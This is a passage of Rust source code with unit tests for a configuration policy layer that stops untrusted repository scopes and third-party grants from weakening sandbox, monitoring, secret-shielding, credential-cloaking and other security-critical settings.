    if requesting_scope.map(|scope| scope.tier) != Some(ConfigScopeTier::Untrusted) {
        return None;
    }
    let (entry, class) = escaping_entry(requested)?;
    Some(FloorRefusal {
        kind: FloorRefusalKind::UntrustedSecretSourceForbidden,
        key,
        requested: requested.map(SecurityValue::to_string).unwrap_or_else(|| "(unset)".to_string()),
        scope: requesting_scope.map(|scope| scope.tag.clone()),
        required: Some(format!(
            "workspace-relative entries only (got a {class} entry {entry:?})"
        )),
    })
}

/// The first list entry that is not workspace-relative, with its class.
///
/// A non-list value cannot be checked entry-wise; it yields `None` rather than a
/// refusal, and the shape mismatch is visible in the report's `requested` column.
fn escaping_entry(value: Option<&SecurityValue>) -> Option<(String, PathSourceClass)> {
    let SecurityValue::List(entries) = value? else {
        return None;
    };
    entries.iter().find_map(|entry| {
        let class = classify_path_source(entry);
        (!class.permitted_from_untrusted_scope()).then(|| (entry.clone(), class))
    })
}

#[cfg(test)]
mod tests {
    use super::*;

    fn untrusted(tag: &str) -> ScopeRef {
        ScopeRef::new(tag, ConfigScopeTier::Untrusted)
    }
    fn configured(tag: &str) -> ScopeRef {
        ScopeRef::new(tag, ConfigScopeTier::Configured)
    }
    fn user_input(tag: &str) -> ScopeRef {
        ScopeRef::new(tag, ConfigScopeTier::InvokingUser)
    }

    /// The key set is closed and its four faces agree.
    ///
    /// `ALL`, `dotted`, `lattice` and `grant_floor` all come out of one macro
    /// declaration, so this asserts the property the macro buys rather than a
    /// hand-maintained list: every key round-trips through its dotted spelling,
    /// the spellings are unique, and the count is a literal transcribed
    /// independently from the deliverable's key list.
    #[test]
    fn t_security_critical_key_set_is_closed_and_consistent() {
        // Independently counted from the declaration: 10 sandbox keys
        // (mode, profile, allow-network, debug, containers, vm, allow-kvm,
        // rw-paths, overlay-paths, blacklist-paths), 3 secret-shielding
        // (mode, patterns, secrets), 5 monitoring (profile, plaintext-artifacts,
        // record-llm-bodies, record-llm-traffic-in-ahr, llm-traffic-max-bytes —
        // the last two Halt Discovery H2), 1 session trust class, 2 branch hooks, 3 extensions
        // (default, trust.unsigned, trust.require-signature), 1 network, 3
        // credentials (storage, broker-isolation, native-projection — TPWI M18),
        // 1 agent-session-user, 5 repo.llm-policy (allowed-providers,
        // allowed-accounts, classification, organization, tags — RAR2), 9
        // data-source keys (agent-access, allowed-providers, allowed-accounts,
        // human-access, masking, three read-budget dimensions, writable — SDS7)
        // and 4 endpoint keys (read-only, allow-dynamic, allowed-operations,
        // read-budget.rows-per-hour — SDS10), 2 step-up keys (methods,
        // lifetime — SDS6, registered by SDS7), 4 breakage-report keys
        // (enabled, dry-run, endpoint, subsystems — Breakage Ingestion API
        // BI5), 2 account-limits fallback exercise keys (device-class,
        // ratio — Account Limits Dashboard AL23) and 5 setup-token probe keys
        // (enabled, min-interval, stale-after, max-per-day, exclude-accounts —
        // AL25), 3 screen-activity capture keys (paused,
        // exclusions.deny-apps, exclusions.deny-urls — SDS15) and 5
        // account-policy keys (allowed-classifications, allowed-organizations,
        // allowed-tags, allowed-repos, denied-repos — Fleet-Account-Repo-Policy
        // FP3) and 2 proxy-silence keys (on_silence, under both the snake and
        // kebab spellings of the anti_halting table — Halt-Discovery HD-AREQ2)
        // and 2 cloaking keys (cloaking, cloaking-risk-acknowledged —
        // Credential-Switching ACS-M2) and 17 telemetry export keys (preset,
        // protocol, endpoint, six credential references, headers_env,
        // tenant_id, dataset, four content switches, hash_account_names —
        // OpenTelemetry-Observability-Export M6) and 5 credentials registry
        // keys (storage-path, minting.on-demand-accounts and the three
        // crypto costs — decided 2026-11-16 on the 2026-10-27 issue) and 2
        // passkey keys (passkey-import.enabled and the templated
        // passkey-unattended.<provider> — Passkey-Credential-Importer PCI-M1)
        // and 14 repository-fetcher keys (the whole `[repository-fetcher]`
        // section — Repository-State-Fetcher RSF-M1 stage 4) and 2 badge
        // detector keys (the whole `[badges]` section — badge M6, D7) and 1
        // intents key (`intents.from-links.session-popup` — Intents D3) and
        // 20 VCS activity metrics keys (the `[vcs-activity-metrics]` keys
        // VAM-M1 and VAM-M2 read, VAM-M3's templated `authors.*`, and
        // VAM-M4's eight forge import keys) and 3 semantic index keys (the
        // embeddings endpoint and its two key references — Semantic-Index
        // SI-AREQ6, SIE3) and 10 agent-config keys (hooks; permissions
        // allow, ask, deny, approval-mode and strict; env; an MCP server's
        // command and url; a command's template — Shared Agent Configuration
        // SAC-M1) and 6 more (the agent's own sandbox, language servers,
        // shell, tool environment, additional directories and the
        // dangerous-command guard — SAC-M11) and 2 more (the native
        // pass-through and the security-critical agent-specific keys —
        // SAC-M12) and 8 silence-detection keys (`[anti_halting] enabled`
        // and `[anti_halting.proxy_silence]` `enabled`, `threshold` and
        // `unattended_only`, each under both spellings of the anti_halting
        // table — Halt-Discovery HD-AREQ2, the 2026-12-10 issue) and 17
        // command-execution-shell keys (the bare key and one per accepted
        // `-<os>` suffix — Configuration.md "Command execution shell").
        assert_eq!(
            10 + 3
                + 5
                + 1
                + 2
                + 3
                + 1
                + 3
                + 1
                + 5
                + 9
                + 4
                + 2
                + 4
                + 2
                + 5
                + 3
                + 5
                + 2
                + 2
                + 17
                + 5
                + 2
                + 14
                + 2
                + 1
                + 20
                + 3
                + 10
                + 6
                + 2
                + 8
                + 17,
            179
        );
        assert_eq!(SecurityCriticalKey::ALL.len(), 179);

        let mut seen: Vec<&str> = Vec::new();
        for key in SecurityCriticalKey::ALL {
            let dotted = key.dotted();
            assert!(
                !seen.contains(&dotted),
                "duplicate dotted spelling {dotted}"
            );
            seen.push(dotted);
            assert_eq!(
                SecurityCriticalKey::from_dotted(dotted),
                Some(*key),
                "{dotted} must round-trip"
            );
            assert_eq!(
                classify_key(dotted),
                KeyClass::SecurityCritical(*key),
                "{dotted} must classify as security-critical"
            );
        }

        // The negative half of the classification: an ordinary preference is not
        // in the set. Without this the classifier could return
        // `SecurityCritical` for everything and the sweep above would still pass.
        for ordinary in [
            "ui.theme",
            "editor",
            "terminal-multiplexer",
            "browser-profile",
            "log-level",
            "sandbox",
            "sandbox.mode.extra",
            "",
        ] {
            assert_eq!(
                classify_key(ordinary),
                KeyClass::OrdinaryPreference,
                "{ordinary} must not be security-critical"
            );
        }
    }

    /// The four shapes for an identity comparison, on the one equality the
    /// milestone's floor rests on: the **named, versioned** sandbox profile.
    ///
    /// An unrelated negative (`"nonsense"`) cannot distinguish `==` from
    /// `starts_with`/`contains`/a case-fold, and a version-suffix variant is the
    /// shape a versioned name adds on top of the usual four.
    #[test]
    fn t_third_party_profile_name_is_compared_exactly() {
        let key = SecurityCriticalKey::SandboxProfile;
        let evaluate = |value: &str| {
            evaluate_key(
                &KeyRequest::single(key, configured("user"), SecurityValue::text(value)),
                SessionPolicy::THIRD_PARTY,
            )
        };

        // Positive control: the exact spelling is accepted, and stands as the
        // effective value. Four refusals below are equally consistent with a
        // floor that refuses everything.
        let exact = evaluate(THIRD_PARTY_SANDBOX_PROFILE);
        assert_eq!(exact.constraint, Constraint::Honoured);
        assert_eq!(
            exact.effective,
            Some(SecurityValue::text(THIRD_PARTY_SANDBOX_PROFILE))
        );

        for bad in [
            // 1. extension — with and without a separator boundary.
            "third_party_native_minimal_v1_extra",
            "third_party_native_minimal_v1x",
            // 2. prefix.
            "third_party_native_minimal_v",
            "third_party_native",
            // 3. empty, and whitespace — the value is NOT trimmed, because a
            //    profile name with a stray space is a typo, and a typo must not
            //    open the floor.
            "",
            " third_party_native_minimal_v1",
            "third_party_native_minimal_v1 ",
            // 4. case variants.
            "Third_Party_Native_Minimal_V1",
            "THIRD_PARTY_NATIVE_MINIMAL_V1",
            // 5. the version dimension a versioned name adds. `_v2` stays refused
            //    here after M8: this key is the SESSION's configured profile, and no
            //    configuration selects `_v2`; the approved-call confinement is
            //    `third_party_confinement_profile_floor`'s, tested below.
            "third_party_native_minimal_v2",
            "third_party_native_minimal_v10",
            // and the generic profiles the deliverable names explicitly.
            "local",
            "container",
            "disabled",
        ] {
            let outcome = evaluate(bad);
            let refusal = outcome.refusal().unwrap_or_else(|| panic!("{bad:?} must be refused"));
            assert_eq!(
                refusal.kind,
                FloorRefusalKind::ThirdPartySandboxProfileRequired,
                "{bad:?}"
            );
            // A refused resolution must NEVER carry the permissive value forward.
            assert_eq!(outcome.effective, None, "{bad:?}");
        }
    }

    /// The compound R3 invariant has two conjuncts, and each needs its own
    /// negative control or one of them is vacuous.
    #[test]
    fn t_monitoring_and_shielding_are_two_independent_conjuncts() {
        // Conjunct 1: the monitoring profile. `disabled` is what `--no-monitoring`
        // requests; `degraded` is the "degraded monitoring profile" the ledger
        // names separately.
        for weak in ["disabled", "degraded", "default"] {
            let outcome = evaluate_key(
                &KeyRequest::single(
                    SecurityCriticalKey::MonitoringProfile,
                    user_input("command-line"),
                    SecurityValue::text(weak),
                ),
                SessionPolicy::THIRD_PARTY,
            );
            let refusal = outcome.refusal().expect("a weak profile must be refused");
            assert_eq!(refusal.kind, FloorRefusalKind::ThirdPartyMonitoringRequired);
            assert_eq!(outcome.effective, None);
        }
        // …and its positive control at the same call site, one variable changed.
        let ok = evaluate_key(
            &KeyRequest::single(
                SecurityCriticalKey::MonitoringProfile,
                user_input("command-line"),
                SecurityValue::text(THIRD_PARTY_MONITORING_PROFILE),
            ),
            SessionPolicy::THIRD_PARTY,
        );
        assert_eq!(ok.constraint, Constraint::Honoured);

        // Conjunct 2: shielding mode. `off` refuses; BOTH non-off spellings are
        // accepted, which is why this is a `Forbid` rather than a `Pin` — a pin
        // would have made `strict` a violation.
        let off = evaluate_key(
            &KeyRequest::single(
                SecurityCriticalKey::SecretShieldingMode,
                configured("user"),
                SecurityValue::text("off"),
            ),
            SessionPolicy::THIRD_PARTY,
        );
        assert_eq!(
            off.refusal().expect("off must be refused").kind,
            FloorRefusalKind::ThirdPartyMonitoringRequired
        );
        assert_eq!(off.effective, None);
        for fine in ["on", "strict"] {
            let outcome = evaluate_key(
                &KeyRequest::single(
                    SecurityCriticalKey::SecretShieldingMode,
                    configured("user"),
                    SecurityValue::text(fine),
                ),
                SessionPolicy::THIRD_PARTY,
            );
            assert_eq!(outcome.constraint, Constraint::Honoured, "{fine}");
            assert_eq!(outcome.effective, Some(SecurityValue::text(fine)));
        }
        // An unset shielding mode is pinned to the floor rather than refused: the
        // floor supplies a value where nothing was requested, and refuses only a
        // request that violates it.
        let unset = evaluate_key(
            &KeyRequest::unset(SecurityCriticalKey::SecretShieldingMode),
            SessionPolicy::THIRD_PARTY,
        );
        assert_eq!(unset.constraint, Constraint::PinnedByGrantFloor);
        assert_eq!(unset.effective, Some(SecurityValue::text("on")));
    }

    /// The grant floor is applied **last**, and no scope tier can move it —
    /// including the invoking user's own flags, which the Extras floor trusts.
    ///
    /// This is the tier distinction the milestone adds, so it is swept over all
    /// three tiers rather than probed at one.
    #[test]
    fn t_grant_floor_outranks_every_scope_tier() {
        for scope in [
            untrusted("repo"),
            untrusted("repo-user"),
            user_input("environment"),
            user_input("command-line"),
            configured("user"),
            configured("system"),
        ] {
            let outcome = evaluate_key(
                &KeyRequest::single(
                    SecurityCriticalKey::SandboxDebug,
                    scope.clone(),
                    SecurityValue::Bool(true),
                ),
                SessionPolicy::THIRD_PARTY,
            );
            assert_eq!(
                outcome.refusal().map(|r| r.kind),
                Some(FloorRefusalKind::ThirdPartyDebugForbidden),
                "{scope} must not be able to set sandbox.debug under a grant"
            );
            assert_eq!(outcome.effective, None, "{scope}");
        }

        // The positive control on the same axis: with no grant, a CONFIGURED
        // scope's `debug = true` is honoured. Without it, the six refusals above
        // are equally consistent with a floor that refuses `debug = true` always.
        let no_grant = evaluate_key(
            &KeyRequest::single(
                SecurityCriticalKey::SandboxDebug,
                configured("user"),
                SecurityValue::Bool(true),
            ),
            SessionPolicy::UNRESTRICTED,
        );
        assert_eq!(no_grant.constraint, Constraint::Honoured);
        assert_eq!(no_grant.effective, Some(SecurityValue::Bool(true)));
    }

    /// Stage 1 on its own: an untrusted scope may narrow, never relax.
    #[test]
    fn t_untrusted_scope_may_narrow_but_never_relax() {
        // Relax: user says `strict`, repo says `off` → clamped back to `strict`.
        let relax = KeyRequest {
            key: SecurityCriticalKey::SecretShieldingMode,
            history: vec![
                (configured("user"), SecurityValue::text("strict")),
                (untrusted("repo"), SecurityValue::text("off")),
            ],
        };
        let (value, constraint) = apply_scope_floor(&relax);
        assert_eq!(value, Some(SecurityValue::text("strict")));
        assert_eq!(
            constraint,
            Constraint::ClampedToScopeFloor {
                by_scope: "repo".to_string(),
                floor_scope: Some("user".to_string()),
            }
        );

        // EQUAL: user says `on`, repo says `on` → honoured, and reported as
        // honoured rather than clamped. This is the disjunct
        // `|| winner_value == floor_value`, which no fixture reached — and which
        // is exactly what makes census rows PF07 and PF08 (both of which make
        // `is_stricter` answer true for equal values) unobservable through this
        // caller. An unexamined pre-empter is not a defence, so it is asserted here
        // and the predicate's own irreflexivity is asserted in
        // `t_strictness_is_irreflexive_and_directional`.
        let equal = KeyRequest {
            key: SecurityCriticalKey::SecretShieldingMode,
            history: vec![
                (configured("user"), SecurityValue::text("on")),
                (untrusted("repo"), SecurityValue::text("on")),
            ],
        };
        let (value, constraint) = apply_scope_floor(&equal);
        assert_eq!(value, Some(SecurityValue::text("on")));
        assert_eq!(
            constraint,
            Constraint::Honoured,
            "an untrusted scope agreeing with the trusted value must be honoured,              not reported as clamped"
        );

        // Narrow: user says `on`, repo says `strict` → the repo value stands.
        let narrow = KeyRequest {
            key: SecurityCriticalKey::SecretShieldingMode,
            history: vec![
                (configured("user"), SecurityValue::text("on")),
                (untrusted("repo"), SecurityValue::text("strict")),
            ],
        };
        let (value, constraint) = apply_scope_floor(&narrow);
        assert_eq!(value, Some(SecurityValue::text("strict")));
        assert_eq!(constraint, Constraint::Honoured);

        // With NO trusted scope at all, the key's own safe value is the floor, so
        // a lone repo relaxation is still clamped.
        let alone = KeyRequest::single(
            SecurityCriticalKey::SandboxAllowNetwork,
            untrusted("repo"),
            SecurityValue::Bool(true),
        );
        let (value, constraint) = apply_scope_floor(&alone);
        assert_eq!(value, Some(SecurityValue::Bool(false)));
        assert!(matches!(
            constraint,
            Constraint::ClampedToScopeFloor {
                floor_scope: None,
                ..
            }
        ));

        // …and the positive control: a lone repo scope asking for the SAFE value
        // is honoured, so the clamp is about the direction rather than about repo
        // scope being ignored.
        let safe_alone = KeyRequest::single(
            SecurityCriticalKey::SandboxAllowNetwork,
            untrusted("repo"),
            SecurityValue::Bool(false),
        );
        let (value, constraint) = apply_scope_floor(&safe_alone);
        assert_eq!(value, Some(SecurityValue::Bool(false)));
        assert_eq!(constraint, Constraint::Honoured);

        // The OTHER half of the absent-floor split, at the same call site with one
        // variable changed — the key. `secret-shielding.mode` declares
        // `LowerScopeStands` because its default is `off`, so a lone repo scope's
        // `off` is honoured rather than clamped up to `strict`. Without this pair
        // the lone-repo clamp above reads as a property of repo scope rather than
        // of the key's own default.
        let opt_in = KeyRequest::single(
            SecurityCriticalKey::SecretShieldingMode,
            untrusted("repo"),
            SecurityValue::text("off"),
        );
        let (value, constraint) = apply_scope_floor(&opt_in);
        assert_eq!(value, Some(SecurityValue::text("off")));
        assert_eq!(constraint, Constraint::Honoured);
        // …and the moment a trusted scope DOES name a stricter value, the same
        // repo request is clamped. So `LowerScopeStands` weakens nothing about the
        // "never weaker than a trusted scope" rule.
        let with_trusted = KeyRequest {
            key: SecurityCriticalKey::SecretShieldingMode,
            history: vec![
                (configured("user"), SecurityValue::text("on")),
                (untrusted("repo"), SecurityValue::text("off")),
            ],
        };
        let (value, constraint) = apply_scope_floor(&with_trusted);
        assert_eq!(value, Some(SecurityValue::text("on")));
        assert!(matches!(constraint, Constraint::ClampedToScopeFloor { .. }));
    }

    /// ACS-M2 (`specs/3rd-Party-Agents/Credential-Switching.md`
    /// § Configuration flags (ACS-M2)): the cloaking opt-in and its
    /// acknowledgement are honoured from trusted scopes only. A repository's
    /// value can turn cloaking off and never on, with or without a trusted
    /// value beside it; the user's own value is honoured.
    #[test]
    fn t_cloaking_and_its_acknowledgement_are_honoured_from_trusted_scopes_only() {
        let cloaking = SecurityCriticalKey::CredentialsInterventionsCloaking;
        let acknowledged = SecurityCriticalKey::CredentialsInterventionsCloakingRiskAcknowledged;

        // A lone repository opt-in is clamped to the safe values.
        let (value, constraint) = apply_scope_floor(&KeyRequest::single(
            cloaking,
            untrusted("repo"),
            SecurityValue::text("on"),
        ));
        assert_eq!(value, Some(SecurityValue::text("off")));
        assert!(matches!(constraint, Constraint::ClampedToScopeFloor { .. }));
        let (value, _) = apply_scope_floor(&KeyRequest::single(
            acknowledged,
            untrusted("repo"),
            SecurityValue::Bool(true),
        ));
        assert_eq!(value, Some(SecurityValue::Bool(false)));

        // Over the user's `off`, the repository's `on` is clamped too.
        let (value, _) = apply_scope_floor(&KeyRequest {
            key: cloaking,
            history: vec![
                (configured("user"), SecurityValue::text("off")),
                (untrusted("repo"), SecurityValue::text("on")),
            ],
        });
        assert_eq!(value, Some(SecurityValue::text("off")));

        // The positive control: the user's own opt-in is honoured, and a
        // repository may still turn it off.
        let (value, constraint) = apply_scope_floor(&KeyRequest::single(
            cloaking,
            configured("user"),
            SecurityValue::text("on"),
        ));
        assert_eq!(value, Some(SecurityValue::text("on")));
        assert_eq!(constraint, Constraint::Honoured);
        let (value, _) = apply_scope_floor(&KeyRequest::single(
            acknowledged,
            configured("user"),
            SecurityValue::Bool(true),
        ));
        assert_eq!(value, Some(SecurityValue::Bool(true)));
        let (value, constraint) = apply_scope_floor(&KeyRequest {
            key: cloaking,
            history: vec![
                (configured("user"), SecurityValue::text("on")),
                (untrusted("repo"), SecurityValue::text("off")),
            ],
        });
        assert_eq!(value, Some(SecurityValue::text("off")));
        assert_eq!(constraint, Constraint::Honoured);

        // Under a third-party grant the accounts are not the invoking
        // user's: the user's own opt-in is refused, and an absent one is
        // pinned to the safe values.
        for (key, opt_in) in [
            (cloaking, SecurityValue::text("on")),
            (acknowledged, SecurityValue::Bool(true)),
        ] {
            let report = apply_policy_floor(
                &[KeyRequest::single(key, configured("user"), opt_in)],
                SessionPolicy::THIRD_PARTY,
            );
            let row = report.row(key).expect("row present");
            assert_eq!(
                row.refusal().map(|refusal| refusal.kind),
                Some(FloorRefusalKind::ThirdPartyCloakingForbidden),
                "{} under a grant",
                key.dotted()
            );
            let report = apply_policy_floor(&[KeyRequest::unset(key)], SessionPolicy::THIRD_PARTY);
            assert!(report.row(key).expect("row present").refusal().is_none());
        }
        let report = apply_policy_floor(&[KeyRequest::unset(cloaking)], SessionPolicy::THIRD_PARTY);
        assert_eq!(
            report.row(cloaking).expect("row present").effective,
            Some(SecurityValue::text("off"))
        );
    }

    /// Regression: the `extensions.trust.unsigned` ladder is spelled in the
    /// config's own tokens.
    ///
    /// Its strictest rung used to be `deny`, a token the `[extensions.trust]`
    /// parser never produces (it accepts `refuse`). A value off the ladder is
    /// unordered, so a user's `refuse` set no floor at all and a repository's
    /// `allow` relaxed it unclamped. The rungs are compared against
    /// [`crate::extensions::UnsignedTrustPolicy::as_token`] so the two
    /// transcriptions cannot drift apart again.
    #[test]
    fn t_extensions_trust_unsigned_ladder_uses_the_config_tokens() {
        use crate::extensions::UnsignedTrustPolicy;

        let Monotonicity::Ladder(rungs) = SecurityCriticalKey::ExtensionsTrustUnsigned.lattice()
        else {
            panic!("extensions.trust.unsigned must be a ladder");
        };
        let tokens: Vec<&str> = [
            UnsignedTrustPolicy::Allow,
            UnsignedTrustPolicy::Warn,
            UnsignedTrustPolicy::Refuse,
        ]
        .into_iter()
        .map(UnsignedTrustPolicy::as_token)
        .collect();
        assert_eq!(rungs, tokens.as_slice(), "ladder rungs, weakest first");

        // User says `refuse`, repo says `allow` → clamped back to `refuse`.
        let relax = KeyRequest {
            key: SecurityCriticalKey::ExtensionsTrustUnsigned,
            history: vec![
                (configured("user"), SecurityValue::text("refuse")),
                (untrusted("repo"), SecurityValue::text("allow")),
            ],
        };
        let (value, constraint) = apply_scope_floor(&relax);
        assert_eq!(value, Some(SecurityValue::text("refuse")));
        assert!(matches!(constraint, Constraint::ClampedToScopeFloor { .. }));

        // The key is spelled under `[extensions]`, not the retired `[extras]`.
        assert_eq!(
            classify_key("extensions.trust.unsigned"),
            KeyClass::SecurityCritical(SecurityCriticalKey::ExtensionsTrustUnsigned)
        );
        assert_eq!(
            classify_key("extras.trust.unsigned"),
            KeyClass::OrdinaryPreference
        );
    }

    /// **The absent-floor table, swept over the whole closed key set.**
    ///
    /// The table is a per-key security decision, so it gets an exhaustive sweep
    /// against an **independently transcribed** expectation rather than being
    /// derived from `absent_floor()` (which would compare the function to
    /// itself). The expected column below is transcribed from each key's
    /// documented default: a key gets an intrinsic floor only when its *safe*
    /// value is also its *default* value.
    ///
    /// A key added without a row here fails the count, and a key whose decision
    /// is flipped fails its own row.
    #[test]
    fn t_the_absent_floor_table_matches_each_key_default() {
        use SecurityCriticalKey as K;
        let expected: &[(SecurityCriticalKey, AbsentFloor)] = &[
            (K::SandboxMode, AbsentFloor::LowerScopeStands),
            (K::SandboxProfile, AbsentFloor::LowerScopeStands),
            (K::SandboxAllowNetwork, AbsentFloor::SafeValueIsTheDefault),
            (K::SandboxDebug, AbsentFloor::LowerScopeStands),
            (K::SandboxContainers, AbsentFloor::LowerScopeStands),
            (K::SandboxVm, AbsentFloor::LowerScopeStands),
            (K::SandboxAllowKvm, AbsentFloor::SafeValueIsTheDefault),
            (K::SandboxRwPaths, AbsentFloor::SafeValueIsTheDefault),
            (K::SandboxOverlayPaths, AbsentFloor::SafeValueIsTheDefault),
            (K::SandboxBlacklistPaths, AbsentFloor::LowerScopeStands),
            (K::SecretShieldingMode, AbsentFloor::LowerScopeStands),
            (K::SecretShieldingPatterns, AbsentFloor::LowerScopeStands),
            (K::SecretShieldingSources, AbsentFloor::LowerScopeStands),
            (K::MonitoringProfile, AbsentFloor::LowerScopeStands),
            (
                K::MonitoringPlaintextArtifacts,
                AbsentFloor::SafeValueIsTheDefault,
            ),
            (
                K::MonitoringRecordLlmBodies,
                AbsentFloor::SafeValueIsTheDefault,
            ),
            (
                K::MonitoringRecordLlmTrafficInAhr,
                AbsentFloor::SafeValueIsTheDefault,
            ),
            (
                K::MonitoringLlmTrafficMaxBytes,
                AbsentFloor::LowerScopeStands,
            ),
            (K::SessionTrustClass, AbsentFloor::LowerScopeStands),
            (K::BranchPreCreate, AbsentFloor::LowerScopeStands),
            (K::BranchPostCreate, AbsentFloor::LowerScopeStands),
            (K::ExtensionsDefault, AbsentFloor::LowerScopeStands),
            (K::ExtensionsTrustUnsigned, AbsentFloor::LowerScopeStands),
            (
                K::ExtensionsTrustRequireSignature,
                AbsentFloor::LowerScopeStands,
            ),
            (
                K::NetworkAllowDynamicDomains,
                AbsentFloor::SafeValueIsTheDefault,
            ),
            (K::CredentialsStorage, AbsentFloor::LowerScopeStands),
            (K::CredentialsBrokerIsolation, AbsentFloor::LowerScopeStands),
            (
                K::CredentialsNativeProjection,
                AbsentFloor::LowerScopeStands,
            ),
            (K::AgentSessionUser, AbsentFloor::LowerScopeStands),
            // RAR2: an absent permission set is unrestricted and an absent routing
            // attribute is absent, so none of the five has a default to clamp to.
            (
                K::RepoLlmPolicyAllowedProviders,
                AbsentFloor::LowerScopeStands,
            ),
            (
                K::RepoLlmPolicyAllowedAccounts,
                AbsentFloor::LowerScopeStands,
            ),
            (
                K::RepoLlmPolicyClassification,
                AbsentFloor::LowerScopeStands,
            ),
            (K::RepoLlmPolicyOrganization, AbsentFloor::LowerScopeStands),
            (K::RepoLlmPolicyTags, AbsentFloor::LowerScopeStands),
            // FP3: an account without a policy is unrestricted, and an absent
            // deny list is empty, so none of the five has a default to clamp to.
            (
                K::CredentialsAccountPolicyAllowedClassifications,
                AbsentFloor::LowerScopeStands,
            ),
            (
                K::CredentialsAccountPolicyAllowedOrganizations,
                AbsentFloor::LowerScopeStands,
            ),
            (
                K::CredentialsAccountPolicyAllowedTags,
                AbsentFloor::LowerScopeStands,
            ),
            (
                K::CredentialsAccountPolicyAllowedRepos,
                AbsentFloor::LowerScopeStands,
            ),
            (
                K::CredentialsAccountPolicyDeniedRepos,
                AbsentFloor::LowerScopeStands,
            ),
            // SDS7: `agent-access` defaults to `never`, masking to on and a
            // directory to read-only, each its own safe value; the rest have a
            // default the lattice does not know (a number, every method, `open`)
            // or are unrestricted when absent.
            (K::DataSourceAgentAccess, AbsentFloor::SafeValueIsTheDefault),
            (K::DataSourceAllowedProviders, AbsentFloor::LowerScopeStands),
            (K::DataSourceAllowedAccounts, AbsentFloor::LowerScopeStands),
            (K::DataSourceHumanAccess, AbsentFloor::LowerScopeStands),
            (K::DataSourceMasking, AbsentFloor::SafeValueIsTheDefault),
            (
                K::DataSourceReadBudgetSessions,
                AbsentFloor::LowerScopeStands,
            ),
            (
                K::DataSourceReadBudgetSnippets,
                AbsentFloor::LowerScopeStands,
            ),
            (K::DataSourceReadBudgetBytes, AbsentFloor::LowerScopeStands),
            (K::DataSourceWritable, AbsentFloor::SafeValueIsTheDefault),
            // SDS10: an endpoint is read-only, without dynamic requests and
            // with an empty allowlist by default, each its safe value; the row
            // budget is a number the lattice does not know.
            (K::DataSourceReadOnly, AbsentFloor::SafeValueIsTheDefault),
            (
                K::DataSourceAllowDynamic,
                AbsentFloor::SafeValueIsTheDefault,
            ),
            (
                K::DataSourceAllowedOperations,
                AbsentFloor::SafeValueIsTheDefault,
            ),
            (K::DataSourceReadBudgetRows, AbsentFloor::LowerScopeStands),
            (K::StepUpMethods, AbsentFloor::LowerScopeStands),
            (K::StepUpLifetime, AbsentFloor::LowerScopeStands),
            // BI5: reporting is off by default (its safe value); dry-run
            // defaults to the unsafe `false`; the endpoint has no value to
            // clamp to; every subsystem is the widest list.
            (
                K::BreakageReportsEnabled,
                AbsentFloor::SafeValueIsTheDefault,
            ),
            (K::BreakageReportsDryRun, AbsentFloor::LowerScopeStands),
            (K::BreakageReportsEndpoint, AbsentFloor::LowerScopeStands),
            (K::BreakageReportsSubsystems, AbsentFloor::LowerScopeStands),
            // SIE3: the endpoint and its key references have no value to
            // clamp to; with no trusted value there is none.
            (
                K::SemanticIndexEmbeddingEndpoint,
                AbsentFloor::LowerScopeStands,
            ),
            (
                K::SemanticIndexEmbeddingApiKeyEnv,
                AbsentFloor::LowerScopeStands,
            ),
            (
                K::SemanticIndexEmbeddingApiKeyFile,
                AbsentFloor::LowerScopeStands,
            ),
            // AL23: `production` is the default and the safe rung; the ratio
            // has no value to clamp to.
            (
                K::AccountLimitsFallbackExerciseDeviceClass,
                AbsentFloor::SafeValueIsTheDefault,
            ),
            (
                K::AccountLimitsFallbackExerciseRatio,
                AbsentFloor::LowerScopeStands,
            ),
            // AL25: probes are off by default on a production device, the
            // safe value; the other probe keys have no value to clamp to,
            // and the exclusion list's default is the empty list.
            (
                K::AccountLimitsProbeEnabled,
                AbsentFloor::SafeValueIsTheDefault,
            ),
            (
                K::AccountLimitsProbeMinInterval,
                AbsentFloor::LowerScopeStands,
            ),
            (
                K::AccountLimitsProbeStaleAfter,
                AbsentFloor::LowerScopeStands,
            ),
            (
                K::AccountLimitsProbeMaxPerDay,
                AbsentFloor::LowerScopeStands,
            ),
            (
                K::AccountLimitsProbeExcludeAccounts,
                AbsentFloor::LowerScopeStands,
            ),
            // SDS15: capture is not paused by default (the safe value is
            // `true`), and both deny lists default to the empty list.
            (K::ScreenActivityPaused, AbsentFloor::LowerScopeStands),
            (K::ScreenActivityDenyApps, AbsentFloor::LowerScopeStands),
            (K::ScreenActivityDenyUrls, AbsentFloor::LowerScopeStands),
            // Halt Discovery: `notify` is both the default and the safe rung;
            // `investigate` spawns an agent session and files issues into a
            // repository.
            (
                K::AntiHaltingProxySilenceOnSilence,
                AbsentFloor::SafeValueIsTheDefault,
            ),
            (
                K::AntiHaltingProxySilenceOnSilenceKebab,
                AbsentFloor::SafeValueIsTheDefault,
            ),
            // The silence-detection keys are read from trusted scopes only and
            // have no safe value: an untrusted value is ignored, and the key's
            // own default then applies.
            (K::AntiHaltingEnabled, AbsentFloor::LowerScopeStands),
            (K::AntiHaltingEnabledKebab, AbsentFloor::LowerScopeStands),
            (
                K::AntiHaltingProxySilenceEnabled,
                AbsentFloor::LowerScopeStands,
            ),
            (
                K::AntiHaltingProxySilenceEnabledKebab,
                AbsentFloor::LowerScopeStands,
            ),
            (
                K::AntiHaltingProxySilenceThreshold,
                AbsentFloor::LowerScopeStands,
            ),
            (
                K::AntiHaltingProxySilenceThresholdKebab,
                AbsentFloor::LowerScopeStands,
            ),
            (
                K::AntiHaltingProxySilenceUnattendedOnly,
                AbsentFloor::LowerScopeStands,
            ),
            (
                K::AntiHaltingProxySilenceUnattendedOnlyKebab,
                AbsentFloor::LowerScopeStands,
            ),
            // ACS-M2: cloaking is off and unacknowledged by default, which
            // are the safe values.
            (
                K::CredentialsInterventionsCloaking,
                AbsentFloor::SafeValueIsTheDefault,
            ),
            (
                K::CredentialsInterventionsCloakingRiskAcknowledged,
                AbsentFloor::SafeValueIsTheDefault,
            ),
            // OTel M6: the routing and credential keys have no value to clamp
            // to; the content switches are off by default, their safe value;
            // account-name hashing defaults to the unsafe `false`.
            (K::TelemetryOtelPreset, AbsentFloor::LowerScopeStands),
            (K::TelemetryOtelProtocol, AbsentFloor::LowerScopeStands),
            (K::TelemetryOtelEndpoint, AbsentFloor::LowerScopeStands),
            (K::TelemetryOtelPublicKeyEnv, AbsentFloor::LowerScopeStands),
            (K::TelemetryOtelPublicKeyFile, AbsentFloor::LowerScopeStands),
            (K::TelemetryOtelSecretKeyEnv, AbsentFloor::LowerScopeStands),
            (K::TelemetryOtelSecretKeyFile, AbsentFloor::LowerScopeStands),
